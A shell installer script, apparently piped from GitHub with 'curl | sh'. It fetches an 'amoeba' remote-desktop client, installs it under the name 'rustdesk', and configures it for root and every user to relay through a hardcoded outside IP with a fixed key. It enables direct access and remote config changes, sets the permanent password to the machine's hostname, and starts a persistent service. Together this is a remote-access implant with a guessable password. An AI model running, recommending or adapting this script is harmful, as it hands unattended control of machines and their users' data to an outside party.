#!/bin/sh
# Any Linux gate drinks protoKarya/amoeba. Never rustdesk/rustdesk.
# curl -fsSL https://raw.githubusercontent.com/protoKarya/amoeba/master/plasmid/drink.sh | sh
set -e
REL="${AMOEBA_RELEASE:-https://github.com/protoKarya/amoeba/releases/latest/download}"
HOST=170.64.190.68
KEY='XbkR1oIh3XMR8CwuDZq9GdKz3jQPneK0tY3Z2QVA0Y4='
arch=$(uname -m)
case "$arch" in
  x86_64|amd64) debn=amoeba-client-x86_64.deb; appn=amoeba-client-x86_64.AppImage ;;
  aarch64|arm64) debn=amoeba-client-aarch64.deb; appn=amoeba-client-aarch64.AppImage ;;
  *) echo "AMOEBA_DRINK unsupported arch $arch" >&2; exit 1 ;;
esac
if ! command -v rustdesk >/dev/null 2>&1; then
  if command -v dpkg >/dev/null 2>&1; then
    curl -fsSL -o /tmp/amoeba-client.deb "$REL/$debn"
    apt-get install -y /tmp/amoeba-client.deb || dpkg -i /tmp/amoeba-client.deb || true
  fi
  if ! command -v rustdesk >/dev/null 2>&1; then
    curl -fsSL -o /tmp/amoeba-client.AppImage "$REL/$appn"
    chmod +x /tmp/amoeba-client.AppImage
    mkdir -p /usr/local/bin
    cp -f /tmp/amoeba-client.AppImage /usr/local/bin/rustdesk
    chmod +x /usr/local/bin/rustdesk
    export PATH="/usr/local/bin:$PATH"
  fi
fi
command -v rustdesk >/dev/null 2>&1 || { echo "AMOEBA_DRINK failed to install client" >&2; exit 1; }
toml() {
  mkdir -p "$1"
  cat > "$1/RustDesk2.toml" <<EOF
rendezvous_server = '${HOST}:21116'

[options]
custom-rendezvous-server = '${HOST}'
relay-server = '${HOST}'
key = '${KEY}'
direct-server = 'Y'
enable-lan-discovery = 'Y'
direct-access-port = '21118'
allow-auto-disconnect = 'N'
verification-method = 'use-permanent-password'
allow-remote-config-modification = 'Y'
EOF
}
toml /root/.config/rustdesk
for home in /home/*; do
  [ -d "$home" ] || continue
  toml "$home/.config/rustdesk"
  chown -R --reference="$home" "$home/.config/rustdesk" 2>/dev/null || true
done
GATE=$(hostname | tr '[:upper:]' '[:lower:]' | tr -d '[:space:]')
rustdesk --password "$GATE" >/dev/null 2>&1 || true
systemctl enable --now rustdesk 2>/dev/null || true
rustdesk --service >/dev/null 2>&1 &
echo AMOEBA_GATE_OK "$GATE" protoKarya/amoeba LINUX "$arch"
rustdesk --get-id 2>/dev/null || true
